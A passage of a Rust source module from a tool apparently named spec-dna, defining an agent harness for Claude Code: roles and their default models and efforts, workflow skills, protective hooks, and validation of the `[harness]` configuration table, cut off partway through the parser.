//! The agent harness (ADR 0004). A role table, the `[harness]` configuration,
//! the generated files for Claude Code (agent files, a team page, a line in
//! `CLAUDE.md`, and a merge into `.claude/settings.json`), and the `check` of
//! these files. docs/harness.md describes the result.
//!
//! The module keeps no prompt text outside the agent texts below. Each
//! generated file has a marker as its last line: `<!-- spec-dna harness v<ver>
//! h:<hash> -->`. The hash covers the text above the marker. Thus `check` can
//! tell a manual edit (SD501) from an old text (SD502).

use crate::adapters::VERSION;
use crate::config::{Fields, Profile};
use crate::diag::{Code, Diag};
use crate::harness_text;
use crate::hash::{hash_normalized, hex};
use crate::json::{self, Value};
use crate::stage::Stage;
use toml::Value as Toml;

pub const SETTINGS: &str = ".claude/settings.json";
pub const CLAUDE: &str = "CLAUDE.md";
pub const AGENTS_DIR: &str = ".claude/agents/";
pub const TEAM_PAGE: &str = ".claude/agents/model-team.md";

const OPEN: &str = "<!-- spec-dna harness v";

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Level {
    None,
    Lean,
    Full,
}

impl Level {
    pub fn name(self) -> &'static str {
        match self {
            Level::None => "none",
            Level::Lean => "lean",
            Level::Full => "full",
        }
    }

    pub fn from_name(s: &str) -> Option<Level> {
        [Level::None, Level::Lean, Level::Full]
            .into_iter()
            .find(|l| l.name() == s)
    }

    /// Returns true if the level installs the role.
    pub fn includes(self, role: Role) -> bool {
        match self {
            Level::None => false,
            Level::Lean => !role.full_only(),
            Level::Full => true,
        }
    }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Role {
    Orchestrator,
    Advisor,
    Verifier,
    /// The agent that reviews a finished change and writes its record (design
    /// 0.8.0, D3 and D71). It comes with the skill `review` where the acceptance
    /// is on: see `Harness::has_role`.
    Acceptor,
    Researcher,
    Implementer,
    CodeSimplifier,
    Helper,
}

impl Role {
    pub const ALL: [Role; 8] = [
        Role::Orchestrator,
        Role::Advisor,
        Role::Verifier,
        Role::Acceptor,
        Role::Researcher,
        Role::Implementer,
        Role::CodeSimplifier,
        Role::Helper,
    ];

    /// The key in `[harness.roles]`.
    pub fn key(self) -> &'static str {
        match self {
            Role::Orchestrator => "orchestrator",
            Role::Advisor => "advisor",
            Role::Verifier => "verifier",
            Role::Acceptor => "acceptor",
            Role::Researcher => "researcher",
            Role::Implementer => "implementer",
            Role::CodeSimplifier => "code-simplifier",
            Role::Helper => "helper",
        }
    }

    pub fn from_key(s: &str) -> Option<Role> {
        Role::ALL.into_iter().find(|r| r.key() == s)
    }

    /// Returns true for a role that only level `full` installs.
    pub fn full_only(self) -> bool {
        matches!(self, Role::Implementer | Role::CodeSimplifier)
    }

    pub fn default_model(self) -> &'static str {
        match self {
            Role::Orchestrator | Role::Verifier | Role::Acceptor => "opus",
            Role::Advisor => "fable",
            Role::Researcher | Role::Helper => "haiku",
            Role::Implementer | Role::CodeSimplifier => "sonnet",
        }
    }

    pub fn default_effort(self) -> Effort {
        match self {
            Role::Orchestrator | Role::Advisor => Effort::XHigh,
            Role::Helper => Effort::Inherit,
            _ => Effort::High,
        }
    }

    /// The generated agent file of the role. The orchestrator and the helper
    /// have none: they are settings.
    pub fn agent(self) -> Option<&'static AgentDef> {
        AGENT_DEFS.iter().find(|a| a.role == self)
    }
}

/// A role of spec-dna 0.5 that does not exist in 0.6. spec-dna keeps no alias:
/// the key of `[harness.roles]` and the word of question 13 give an error.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum GoneRole {
    /// `reviewer` is now `verifier`.
    Reviewer,
    /// `spec-writer` ended. The stage skills replace it.
    SpecWriter,
}

impl GoneRole {
    pub const ALL: [GoneRole; 2] = [GoneRole::Reviewer, GoneRole::SpecWriter];

    pub fn key(self) -> &'static str {
        match self {
            GoneRole::Reviewer => "reviewer",
            GoneRole::SpecWriter => "spec-writer",
        }
    }

    pub fn from_key(s: &str) -> Option<GoneRole> {
        GoneRole::ALL.into_iter().find(|g| g.key() == s)
    }

    /// The error for a key of `[harness.roles]`.
    pub fn config_message(self) -> String {
        let key = self.key();
        match self {
            GoneRole::Reviewer => {
                format!("`harness.roles.{key}`: the role is now `verifier`; rename the key")
            }
            GoneRole::SpecWriter => format!(
                "`harness.roles.{key}`: the role ended, and the stage skills of `[harness] skills` replace it; remove the key"
            ),
        }
    }

    /// The error for a word of question 13 (`role=model[:effort]`).
    pub fn word_message(self) -> String {
        let key = self.key();
        match self {
            GoneRole::Reviewer => {
                format!("the role `{key}` is now `verifier`; rename the word")
            }
            GoneRole::SpecWriter => format!(
                "the role `{key}` ended, and the stage skills of `[harness] skills` replace it; remove the word"
            ),
        }
    }

    /// Returns true if `error` holds the message of a word of question 13.
    /// `init` gives exit code 3 for it, as for the key of the table.
    pub fn is_word_error(error: &str) -> bool {
        GoneRole::ALL
            .into_iter()
            .any(|g| error.contains(&g.word_message()))
    }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Effort {
    /// No effort is written: the session keeps its own.
    Inherit,
    Low,
    Medium,
    High,
    XHigh,
    Max,
}

impl Effort {
    pub fn name(self) -> &'static str {
        match self {
            Effort::Inherit => "inherit",
            Effort::Low => "low",
            Effort::Medium => "medium",
            Effort::High => "high",
            Effort::XHigh => "xhigh",
            Effort::Max => "max",
        }
    }

    pub fn from_name(s: &str) -> Option<Effort> {
        [
            Effort::Inherit,
            Effort::Low,
            Effort::Medium,
            Effort::High,
            Effort::XHigh,
            Effort::Max,
        ]
        .into_iter()
        .find(|e| e.name() == s)
    }
}

/// The model of a role for one adapter (`claude-code`).
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Model {
    /// The role is off.
    None,
    /// The agent file gets `model: inherit`. For the orchestrator and the
    /// helper, spec-dna writes no key.
    Inherit,
    /// An alias (`opus`) or a model id.
    Id(String),
}

impl Model {
    /// Reads a model value: a keyword (`none`, `inherit`) or a model.
    pub fn parse(s: &str) -> Model {
        match s {
            "none" => Model::None,
            "inherit" => Model::Inherit,
            _ => Model::Id(s.to_string()),
        }
    }

    pub fn name(&self) -> &str {
        match self {
            Model::None => "none",
            Model::Inherit => "inherit",
            Model::Id(s) => s,
        }
    }
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct RoleCfg {
    pub role: Role,
    pub model: Model,
    pub effort: Effort,
    /// The advisor only: the model of the `fallback-advisor` agent.
    pub agent: Model,
    /// The orchestrator only: the models of `fallbackModel`.
    pub fallback: Vec<String>,
    /// The acceptor only: the key `advisor` as the file has it. `None`: no key,
    /// and the profile gives the value ([`Harness::acceptor_advisor`]).
    pub advisor: Option<bool>,
}

impl RoleCfg {
    pub fn new(role: Role) -> RoleCfg {
        RoleCfg {
            role,
            model: Model::Id(role.default_model().to_string()),
            effort: role.default_effort(),
            agent: if role == Role::Advisor {
                Model::Id("opus".into())
            } else {
                Model::None
            },
            fallback: if role == Role::Orchestrator {
                vec!["opus".into(), "sonnet".into()]
            } else {
                Vec::new()
            },
            advisor: None,
        }
    }
}

/// A skill of the workflow pack that `init` writes (`[harness] skills`). The
/// variants have the order of D2, and `skills.sort()` uses it.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum Skill {
    Brainstorm,
    Specify,
    Clarify,
    WritePlan,
    Execute,
    Tdd,
    Review,
    Verify,
    Finish,
    Debug,
    PostMortem,
}

/// The kind of a skill (D2): a stage skill binds to a step that `next` names,
/// and an event skill binds to an event.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum SkillKind {
    Stage,
    Event,
}

impl SkillKind {
    pub fn name(self) -> &'static str {
        match self {
            SkillKind::Stage => "stage",
            SkillKind::Event => "event",
        }
    }
}

/// The names of 0.6 that end in 0.7.0 (`review` stays). A key with one of them
/// is an error, and `upgrade` renames it. spec-dna keeps no alias.
pub const GONE_SKILLS: [&str; 3] = ["intent", "spec", "plan"];

/// The skill files of 0.6 that 0.7.0 does not write. SD503 does not count
/// them, so the pull request of the pin can delete them. `init` removes an
/// unedited one.
pub(crate) const OLD_SKILL_PATHS: [&str; 3] = [
    ".claude/skills/spec-dna-intent/SKILL.md",
    ".claude/skills/spec-dna-spec/SKILL.md",
    ".claude/skills/spec-dna-plan/SKILL.md",
];

/// The error for a name of 0.6 that ended, or `None` for another name. The
/// message names the new names and the command that renames them.
pub fn gone_skill_message(name: &str) -> Option<String> {
    GONE_SKILLS.contains(&name).then(|| {
        format!(
            "the skill `{name}` ended in 0.7.0; `intent` is now `brainstorm`, `spec` is now `specify` and `clarify`, and `plan` is now `write-plan`. Run `spec-dna upgrade` to rename them"
        )
    })
}

/// The error for a name of 0.6 in an answer of `init` (the answers file, or
/// the parts line of question 12). `upgrade` never changes an answers file,
/// so the message names the new names only.
pub fn gone_skill_answer_message(name: &str) -> Option<String> {
    let to = match name {
        "intent" => "`brainstorm`",
        "spec" => "`specify` and `clarify`",
        "plan" => "`write-plan`",
        _ => return None,
    };
    Some(format!("the skill `{name}` ended in 0.7.0; use {to}"))
}

impl Skill {
    pub const ALL: [Skill; 11] = [
        Skill::Brainstorm,
        Skill::Specify,
        Skill::Clarify,
        Skill::WritePlan,
        Skill::Execute,
        Skill::Tdd,
        Skill::Review,
        Skill::Verify,
        Skill::Finish,
        Skill::Debug,
        Skill::PostMortem,
    ];

    /// The value in `skills`, and the name that `next` prints: `write-plan`.
    pub fn key(self) -> &'static str {
        match self {
            Skill::Brainstorm => "brainstorm",
            Skill::Specify => "specify",
            Skill::Clarify => "clarify",
            Skill::WritePlan => "write-plan",
            Skill::Execute => "execute",
            Skill::Tdd => "tdd",
            Skill::Review => "review",
            Skill::Verify => "verify",
            Skill::Finish => "finish",
            Skill::Debug => "debug",
            Skill::PostMortem => "post-mortem",
        }
    }

    pub fn from_key(s: &str) -> Option<Skill> {
        Skill::ALL.into_iter().find(|k| k.key() == s)
    }

    /// The name of the skill: `spec-dna-write-plan`.
    pub fn name(self) -> String {
        format!("spec-dna-{}", self.key())
    }

    /// The path of the file: `.claude/skills/spec-dna-write-plan/SKILL.md`.
    pub fn path(self) -> String {
        format!(".claude/skills/{}/SKILL.md", self.name())
    }

    /// The path of the copy in the neutral folder (ADR 0038):
    /// `.agents/skills/spec-dna-write-plan/SKILL.md`.
    pub fn copy_path(self) -> String {
        format!("{NEUTRAL_DIR}{}/SKILL.md", self.name())
    }

    pub fn kind(self) -> SkillKind {
        match self {
            Skill::Debug | Skill::PostMortem => SkillKind::Event,
            _ => SkillKind::Stage,
        }
    }

    /// The stage of a stage skill (D2), or `None` for an event skill.
    pub fn stage(self) -> Option<Stage> {
        match self {
            Skill::Brainstorm => Some(Stage::Plan),
            Skill::Specify | Skill::Clarify => Some(Stage::Design),
            Skill::WritePlan | Skill::Execute => Some(Stage::Build),
            Skill::Tdd => Some(Stage::Test),
            Skill::Review | Skill::Verify => Some(Stage::Deploy),
            Skill::Finish => Some(Stage::Closed),
            Skill::Debug | Skill::PostMortem => None,
        }
    }

    /// True for the 7 skills that D2 turns on. This is a fact of the design, and
    /// it does not change with a table of verdicts. The 4 other skills
    /// (`execute`, `tdd`, `verify` and `debug`) are off in D2 until a verdict
    /// gives them `on`. The skill `accept` of part A merged into `review` (design
    /// 0.8.0, D71), so it is not a skill.
    pub fn in_d2(self) -> bool {
        !matches!(
            self,
            Skill::Execute | Skill::Tdd | Skill::Verify | Skill::Debug
        )
    }

    /// True if the skill is on by default in this release (ADR 0023): the rule
    /// reads the 7 skills of D2, the table of the release and the constant
    /// `DEFAULT_ON_NEEDS_VERDICT_ON`. `init` at the level `lean` writes the
    /// skills that give true, `upgrade` renames to them, and `skill list` and
    /// SD507 report them.
    pub fn default_on(self) -> bool {
        crate::verdict::default_on(self.key(), self.in_d2())
    }
}

/// The 11 names, with commas, for a message.
pub fn skill_keys() -> String {
    let keys: Vec<&str> = Skill::ALL.iter().map(|s| s.key()).collect();
    keys.join(", ")
}

/// `[harness] protect-tests`: when the hook asks before an edit of a test.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Protect {
    FixBranches,
    Always,
    Off,
}

impl Protect {
    pub fn name(self) -> &'static str {
        match self {
            Protect::FixBranches => "fix-branches",
            Protect::Always => "always",
            Protect::Off => "off",
        }
    }

    pub fn from_name(s: &str) -> Option<Protect> {
        [Protect::FixBranches, Protect::Always, Protect::Off]
            .into_iter()
            .find(|p| p.name() == s)
    }
}

/// The path of the review policy file (`[harness] review-md`).
pub const REVIEW: &str = "REVIEW.md";

/// The `[harness]` table.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Harness {
    pub level: Level,
    pub deny: Vec<String>,
    pub context_meter: Vec<u32>,
    pub subagent_meter: u32,
    pub fanout_cap: u32,
    /// One entry for each role, in the order of `Role::ALL`.
    pub roles: Vec<RoleCfg>,
    /// The effort for each model alias, for a switch with `/model`.
    pub efforts: Vec<(String, Effort)>,
    /// The stage skills to write, in the order of `Skill`.
    pub skills: Vec<Skill>,
    /// The profile of the project (design 0.8.0, D76). The text of a skill is a
    /// function of it. `Config::parse` and `init` set it, and `toml_section`
    /// does not write it. `Harness::new` and `parse` give `standard`.
    pub profile: Profile,
    /// True: write `REVIEW.md`.
    pub review_md: bool,
    pub protect_tests: Protect,
    /// `[harness] protect-approvals` (owner review of 0.7.0, item 2). `None`:
    /// the file has no such key, and the hook is off. `init` keeps the value
    /// that a file sets, and it writes `true` for `strict` in a file that has
    /// no key.
    pub protect_approvals: Option<bool>,
    /// `[harness] agents-skills` (ADR 0038): `true` writes a copy of each
    /// generated skill into `.agents/skills/`, `false` removes the copies, and
    /// `None` (no key) reads and writes nothing there.
    pub agents_skills: Option<bool>,
    /// `[harness] subagent-card`: the hooks `subagent-card` and `return-state`.
    /// `None`: the file has no such key, and the hooks are off. `init` writes
    /// the key in a new configuration only.
    pub subagent_card: Option<bool>,
    /// `[harness] fix-limit`: the limit of the hook `fix-limit`, and 0 turns it
    /// off. `None`: as for `subagent_card`.
    pub fix_limit: Option<u32>,
    /// `[harness] return-states` (design 0.8.2, D105): the 4 lines of the return
    /// states, in the order of the 4 meanings (complete, complete with concerns,
    /// needs context, blocked), or `[]` for no state. `None`: the file has no
    /// such key, and the lines are those of 0.8.1.
    pub return_states: Option<Vec<String>>,
    /// `[harness] card-agents` (D105): the agents that get the card and the
    /// check of `return-state`. The entries are `*`, `spec-dna` and names.
    /// `None`: the file has no such key, and the list is `["*"]`.
    pub card_agents: Option<Vec<String>>,
    /// The folders of the `intent` layer, from the repository root, one for
    /// each root. `Config::parse` sets them, as it sets `tests`. `parse`
    /// leaves the list empty, and `toml_section` does not write it.
    pub intent_dirs: Vec<String>,
    /// The globs of `[evidence] tests`. `Config::parse` sets them, so the
    /// harness of a base commit has the globs of that base. `parse` leaves
    /// the list empty, and `toml_section` does not write it.
    #[allow(dead_code)] // The hook `protect-tests` (step 4, S4) reads it.
    pub tests: Vec<String>,
    /// True: `[change] policy` is `none`, so no change has a class. Only `init`
    /// sets it, for `warnings`. Each other reader has false, so `upgrade` gives
    /// no warning of it. `toml_section` does not write it.
    pub no_change_class: bool,
}

pub const DEFAULT_CONTEXT_METER: [u32; 2] = [300_000, 600_000];
pub const DEFAULT_SUBAGENT_METER: u32 = 250_000;
pub const DEFAULT_FANOUT_CAP: u32 = 10;

/// The aliases of Claude Code and their model ids, for `modelSettings`.
const MODEL_IDS: [(&str, &str); 4] = [
    ("fable", "claude-fable-5-2"),
    ("opus", "claude-opus-5-5"),
    ("sonnet", "claude-sonnet-5-5"),
    ("haiku", "claude-haiku-5-5"),
];

/// Returns the model id for `modelSettings`. An alias gives its id, and any
/// other plain value is the id. A value with a context suffix (`opus[1m]`) or
/// a keyword of Claude Code has no id.
pub fn model_id(model: &str) -> Option<String> {
    if model.contains('[') || matches!(model, "opusplan" | "default" | "best") {
        return None;
    }
    Some(
        MODEL_IDS
            .iter()
            .find(|(a, _)| *a == model)
            .map_or(model, |(_, id)| id)
            .to_string(),
    )
}

/// The rank of a known alias: a higher number is a stronger model.
fn rank(model: &str) -> Option<u8> {
    let alias = model.split('[').next().unwrap_or(model);
    match alias {
        "fable" => Some(4),
        "opus" => Some(3),
        "sonnet" => Some(2),
        "haiku" => Some(1),
        _ => None,
    }
}

/// Returns true if a deny entry removes the whole tool: the tool name, or the
/// name with a rule that matches every use (`Tool(*)`, `Tool(**)`).
fn denies(deny: &[String], tool: &str) -> bool {
    deny.iter().any(|d| {
        d == tool
            || d.strip_prefix(tool)
                .is_some_and(|r| r == "(*)" || r == "(**)")
    })
}

/// Returns true if a model id has the word `haiku`, in any case.
pub fn is_haiku(model: &str) -> bool {
    model.to_ascii_lowercase().contains("haiku")
}

fn token(s: &str, key: &str, what: &str) -> Result<(), String> {
    if s.is_empty() || s.contains(char::is_whitespace) {
        return Err(format!(
            "`{key}` must be {what}: a string that is not empty and has no spaces"
        ));
    }
    Ok(())
}

/// The most bytes of one line of `[harness] return-states`.
const STATE_LINE_MAX: usize = 40;
/// The most bytes of the 4 lines of `[harness] return-states` together. The card
/// of `acceptor` then has 800 bytes or fewer.
const STATE_LINES_MAX: usize = 80;
/// The most entries of `[harness] card-agents`, and the most characters of a name.
const CARD_AGENTS_MAX: usize = 32;
const AGENT_NAME_MAX: usize = 64;

/// Reads `[harness] return-states` (design 0.8.2, D105): a list of 4 lines or
/// `[]`. A line has 1 to 40 bytes of `A` to `Z`, `a` to `z`, `0` to `9`, a space,
/// `_`, `-`, `:` and `.`, and no space at its 2 ends. The 4 lines are
/// different, and they have 80 bytes or fewer together. The character set
/// keeps each line safe in a quoted word of a shell command.
fn parse_return_states(v: Option<&Toml>) -> Result<Option<Vec<String>>, String> {
    let Some(v) = v else { return Ok(None) };
    let key = "harness.return-states";
    let list = v
        .as_array()
        .and_then(|a| a.iter().map(|x| x.as_str().map(str::to_string)).collect())
        .ok_or_else(|| format!("`{key}` must be a list of 4 lines, or `[]`"))
        .and_then(|l: Vec<String>| {
            if l.is_empty() || l.len() == 4 {
                Ok(l)
            } else {
                Err(format!(
                    "`{key}` must hold 4 lines, or none; it holds {}",
                    l.len()
                ))
            }
        })?;
    let ok_char = |c: char| c.is_ascii_alphanumeric() || " _-:.".contains(c);
    for (i, line) in list.iter().enumerate() {
        if line.is_empty() || line.len() > STATE_LINE_MAX {
            return Err(format!(
                "`{key}` line {} must have 1 to {STATE_LINE_MAX} bytes",
                i + 1
            ));
        }
        if !line.chars().all(ok_char) {
            return Err(format!(
                "`{key}` line {} has a character that is not allowed; use `A` to `Z`, `a` to `z`, `0` to `9`, a space, `_`, `-`, `:` and `.`",
                i + 1
            ));
        }
        if line.starts_with(' ') || line.ends_with(' ') {
            return Err(format!(
                "`{key}` line {} must have no space at its start or its end",
                i + 1
            ));
        }
        if list[..i].contains(line) {
            return Err(format!("`{key}` line {} repeats an earlier line", i + 1));
        }
    }
    if list.iter().map(String::len).sum::<usize>() > STATE_LINES_MAX {
        return Err(format!(
            "`{key}` has more than {STATE_LINES_MAX} bytes in the 4 lines together"
        ));
    }
    Ok(Some(list))
}

/// Reads `[harness] card-agents` (design 0.8.2, D105): 1 to 32 entries. An entry
/// is `*` (alone), `spec-dna` or a name of 1 to 64 characters of `A` to `Z`, `a`
/// to `z`, `0` to `9`, `_` and `-`. `[]` is an error: `subagent-card = false`
/// turns the card off.
fn parse_card_agents(v: Option<&Toml>) -> Result<Option<Vec<String>>, String> {
    let Some(v) = v else { return Ok(None) };
    let key = "harness.card-agents";
    let list: Vec<String> = v
        .as_array()
        .and_then(|a| a.iter().map(|x| x.as_str().map(str::to_string)).collect())
        .ok_or_else(|| format!("`{key}` must be a list of agent names"))?;
    if list.is_empty() || list.len() > CARD_AGENTS_MAX {
        return Err(format!(
            "`{key}` must have 1 to {CARD_AGENTS_MAX} entries; to turn the card off, set `subagent-card = false`"
        ));
    }
    for name in &list {
        let ok = name == "*"
            || (!name.is_empty()
                && name.len() <= AGENT_NAME_MAX
                && name
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-'));
        if !ok {
            return Err(format!(
                "`{key}` entry `{name}` is not valid; use `*`, `spec-dna` or a name of 1 to {AGENT_NAME_MAX} characters of `A` to `Z`, `a` to `z`, `0` to `9`, `_` and `-`"
            ));
        }
    }
    if list.len() > 1 && list.iter().any(|n| n == "*") {
        return Err(format!("`{key}`: the entry `*` must stand alone"));
    }
    Ok(Some(list))
}

impl Harness {
    /// The defaults for a level (ADR 0004, "Roles").
    pub fn new(level: Level) -> Harness {
        Harness {
            level,
            deny: Vec::new(),
            context_meter: DEFAULT_CONTEXT_METER.to_vec(),
            subagent_meter: DEFAULT_SUBAGENT_METER,
            fanout_cap: DEFAULT_FANOUT_CAP,
            roles: Role::ALL.iter().map(|r| RoleCfg::new(*r)).collect(),
            efforts: vec![("sonnet".into(), Effort::High)],
            skills: Vec::new(),
            profile: Profile::Standard,
            review_md: false,
            protect_tests: Protect::Off,
            protect_approvals: None,
            agents_skills: None,
            subagent_card: None,
            fix_limit: None,
            return_states: None,
            card_agents: None,
            intent_dirs: Vec::new(),
            tests: Vec::new(),
            no_change_class: false,
        }
    }

    /// True if the configuration writes the document at `path`: `REVIEW.md`
    /// or a stage skill. At level `none`, `init` writes nothing.
    pub fn writes_doc(&self, path: &str) -> bool {
        self.level != Level::None
            && ((self.review_md && path == REVIEW) || self.skills.iter().any(|s| s.path() == path))
    }

    /// True if the configuration writes the copies in `.agents/skills/`.
    pub fn copies_on(&self) -> bool {
        self.agents_skills == Some(true)
    }

    pub fn cfg(&self, role: Role) -> &RoleCfg {
        &self.roles[Role::ALL.iter().position(|r| *r == role).unwrap_or(0)]
    }

    pub fn cfg_mut(&mut self, role: Role) -> &mut RoleCfg {
        let i = Role::ALL.iter().position(|r| *r == role).unwrap_or(0);
        &mut self.roles[i]
    }

    /// Returns true if the level includes the role and the configuration uses
    /// it. The role `acceptor` comes with the skill `review` where the acceptance
    /// is on: a configuration with no such skill has no role of that name, and the
    /// profile `lite` has none at any level (design 0.8.0, D71 item 4).
    pub fn has_role(&self, role: Role) -> bool {
        self.level.includes(role)
            && (role != Role::Acceptor
                || (self.profile != Profile::Lite && self.skills.contains(&Skill::Review)))
    }

    /// Returns true for the entry of the role `acceptor` that a person set, in a
    /// configuration that has no such role (the skill `review` is off, or the
    /// profile is `lite`). The entry has no effect there, and `init` writes it
    /// again, so that the value is back when the skill `review` returns. The key
    /// `advisor` alone never keeps the entry (design 0.8.0, D81 item 8), but a
    /// kept entry keeps its `advisor`.
    fn keeps_entry(&self, role: Role) -> bool {
        let (c, d) = (self.cfg(role), RoleCfg::new(role));
        role == Role::Acceptor
            && self.level.includes(role)
            && (c.model != d.model || c.effort != d.effort)
    }

    /// The key `advisor` of the role `acceptor` as the run time reads it: the
    /// value of the file, or the default of the profile when the key is absent.
    /// The default is `true` in `strict` and `false` in the other profiles (D81
    /// item 2). With `false`, the agent file has the line `ACCEPTOR_NO_ADVISOR`.
    pub fn acceptor_advisor(&self) -> bool {
        self.cfg(Role::Acceptor)
            .advisor
            .unwrap_or_else(|| default_acceptor_advisor(self.profile))
    }

    /// Returns true if the level includes the role and the role is not off.
    pub fn on(&self, role: Role) -> bool {
        self.has_role(role) && self.cfg(role).model != Model::None
    }

    pub fn context_hook_on(&self) -> bool {
        self.level != Level::None && (!self.context_meter.is_empty() || self.subagent_meter > 0)
    }

    pub fn fanout_hook_on(&self) -> bool {
        self.level != Level::None && self.fanout_cap > 0
    }

    /// True if the configuration writes the hook `protect-tests`: the key is
    /// not `off`, and `[evidence] tests` has a glob.
    pub fn protect_hook_on(&self) -> bool {
        self.level != Level::None && self.protect_tests != Protect::Off && !self.tests.is_empty()
    }

    /// True if the configuration writes the hook `protect-approvals`: the key
    /// is `true`, and the project has a folder of the `intent` layer.
    pub fn approvals_hook_on(&self) -> bool {
        self.level != Level::None
            && self.protect_approvals == Some(true)
            && !self.intent_dirs.is_empty()
    }

    /// True if the configuration writes the hooks `subagent-card` and
    /// `return-state`: the key is `true`.
    pub fn card_hook_on(&self) -> bool {
        self.level != Level::None && self.subagent_card == Some(true)
    }

    /// True if the configuration writes the hook `fix-limit`: the key is above
    /// 0.
    pub fn fix_hook_on(&self) -> bool {
        self.level != Level::None && self.fix_limit.is_some_and(|n| n > 0)
    }

    /// The return states of the configuration (D105).
    pub fn states(&self) -> harness_text::States {
        harness_text::States::of(self.return_states.as_deref())
    }

    /// True if the configuration writes the hook `return-state`: the card hook
    /// is on, and the return states are not off.
    pub fn state_hook_on(&self) -> bool {
        self.card_hook_on() && self.states() != harness_text::States::Off
    }

    /// The agent types that the commands of `subagent-card` and `return-state`
    /// carry as `--agent` (D105). `spec-dna` stands for the agents whose file the
    /// configuration writes, and `general-purpose`. No name: the key is absent or
    /// `["*"]`, so the commands have no flag and the hooks act for each agent.
    pub fn card_agent_names(&self) -> Vec<String> {
        let Some(list) = self.card_agents.as_ref().filter(|l| l.as_slice() != ["*"]) else {
            return Vec::new();
        };
        let mut out: Vec<String> = Vec::new();
        let mut put = |name: &str| {
            if !out.iter().any(|n| n == name) {
                out.push(name.to_string());
            }
        };
        for entry in list {
            if entry == "spec-dna" {
                for def in AGENT_DEFS.iter().filter(|d| self.writes_agent(d)) {
                    put(def.name);
                }
                put("general-purpose");
            } else {
                put(entry);
            }
        }
        out
    }

    /// True if `generated_files` has the agent file of `def`.
    fn writes_agent(&self, def: &AgentDef) -> bool {
        let c = self.cfg(def.role);
        let model = if def.role == Role::Advisor {
            &c.agent
        } else {
            &c.model
        };
        self.level != Level::None && self.on(def.role) && *model != Model::None
    }

    /// Reads the `[harness]` table. With level `none`, it still reads the other
    /// keys, but it does not check the roles against the level.
    pub fn parse(v: &Toml) -> Result<Harness, String> {
        let tbl = v.as_table().ok_or("`harness` must be a table")?;
        let mut f = Fields::new(tbl, "harness.");
        let name = f.req_str("level")?;
        let level = Level::from_name(&name).ok_or_else(|| {
            format!("`harness.level` must be \"none\", \"lean\" or \"full\", not `{name}`")
        })?;
        let mut h = Harness::new(level);
        for d in f.opt_strs("deny")? {
            token(&d, "harness.deny", "a tool name")?;
            if !h.deny.contains(&d) {
                h.deny.push(d);
            }
        }
        if let Some(v) = f.take("context-meter") {
            let bad = || {
                "`harness.context-meter` must be an array of positive integers in ascending order"
                    .to_string()
            };
            let arr = v.as_array().ok_or_else(bad)?;
            let mut out: Vec<u32> = Vec::new();
            for x in arr {
                match x {
                    Toml::Integer(n) if *n > 0 && *n <= i64::from(u32::MAX) => out.push(*n as u32),
                    _ => return Err(bad()),
                }
            }
            if out.windows(2).any(|w| w[0] >= w[1]) {
                return Err(bad());
            }
            h.context_meter = out;
        }
        if let Some(n) = f.opt_u32("subagent-meter")? {
            h.subagent_meter = n;
        }
        if let Some(n) = f.opt_u32("fanout-cap")? {
            h.fanout_cap = n;
        }
        let mut skills: Vec<Skill> = Vec::new();
        for name in f.opt_strs("skills")? {
            let skill = Skill::from_key(&name).ok_or_else(|| {
                if let Some(gone) = gone_skill_message(&name) {
                    return format!("`harness.skills`: {gone}");
                }
                format!(
                    "`harness.skills`: unknown skill `{name}`; use {}",
                    skill_keys()
                )
            })?;
            if skills.contains(&skill) {
                return Err(format!("`harness.skills` lists `{name}` more than once"));
            }
            skills.push(skill);
        }
        skills.sort();
        h.skills = skills;
        match f.take("review-md") {
            None => {}
            Some(Toml::Boolean(b)) => h.review_md = *b,
            Some(_) => return Err("`harness.review-md` must be true or false".into()),
        }
        match f.take("protect-tests") {
            None => {}
            Some(v) => {
                h.protect_tests = v.as_str().and_then(Protect::from_name).ok_or_else(|| {
                    let got = match v {
                        Toml::String(s) => format!("`{s}`"),
                        other => format!("a {}", other.type_str()),
                    };
                    format!(
                        "`harness.protect-tests` must be \"fix-branches\", \"always\" or \"off\", not {got}"
                    )
                })?;
            }
        }
        match f.take("protect-approvals") {
            None => {}
            Some(Toml::Boolean(b)) => h.protect_approvals = Some(*b),
            Some(_) => return Err("`harness.protect-approvals` must be true or false".into()),
        }
        match f.take("agents-skills") {
            None => {}
            Some(Toml::Boolean(b)) => h.agents_skills = Some(*b),
            Some(_) => return Err("`harness.agents-skills` must be true or false".into()),
        }
        match f.take("subagent-card") {
            None => {}
            Some(Toml::Boolean(b)) => h.subagent_card = Some(*b),
            Some(_) => return Err("`harness.subagent-card` must be true or false".into()),
        }
        h.fix_limit = f.opt_u32("fix-limit")?;
        h.card_agents = parse_card_agents(f.take("card-agents"))?;
        h.return_states = parse_return_states(f.take("return-states"))?;
        if let Some(v) = f.take("roles") {
            let roles = v.as_table().ok_or("`harness.roles` must be a table")?;
            // A role of 0.5 gives its own error, before any other key is read.
            if let Some(gone) = roles.keys().find_map(|k| GoneRole::from_key(k)) {
                return Err(gone.config_message());
            }
            for (key, rv) in roles {
                let role = Role::from_key(key).ok_or_else(|| {
                    let keys: Vec<&str> = Role::ALL.iter().map(|r| r.key()).collect();
                    format!(
                        "`harness.roles.{key}`: unknown role; use {}",
                        keys.join(", ")
                    )
                })?;
                if level != Level::None && !level.includes(role) {
                    return Err(format!("`harness.roles.{key}`: the role is in level full"));
                }
                let rt = rv
                    .as_table()
                    .ok_or_else(|| format!("`harness.roles.{key}` must be a table"))?;
                *h.cfg_mut(role) = parse_role(role, rt)?;
            }
        }
        if let Some(v) = f.take("efforts") {
            let tbl = v.as_table().ok_or("`harness.efforts` must be a table")?;
            h.efforts.clear();
            for (model, ev) in tbl {
                let key = format!("harness.efforts.{model}");
                token(model, "harness.efforts", "a model name")?;
                let e = ev
                    .as_str()
                    .and_then(Effort::from_name)
                    .filter(|e| *e != Effort::Max)
                    .ok_or_else(|| {
                        format!("`{key}` must be \"low\", \"medium\", \"high\", \"xhigh\" or \"inherit\"")
                    })?;
                h.efforts.push((model.clone(), e));
            }
        }
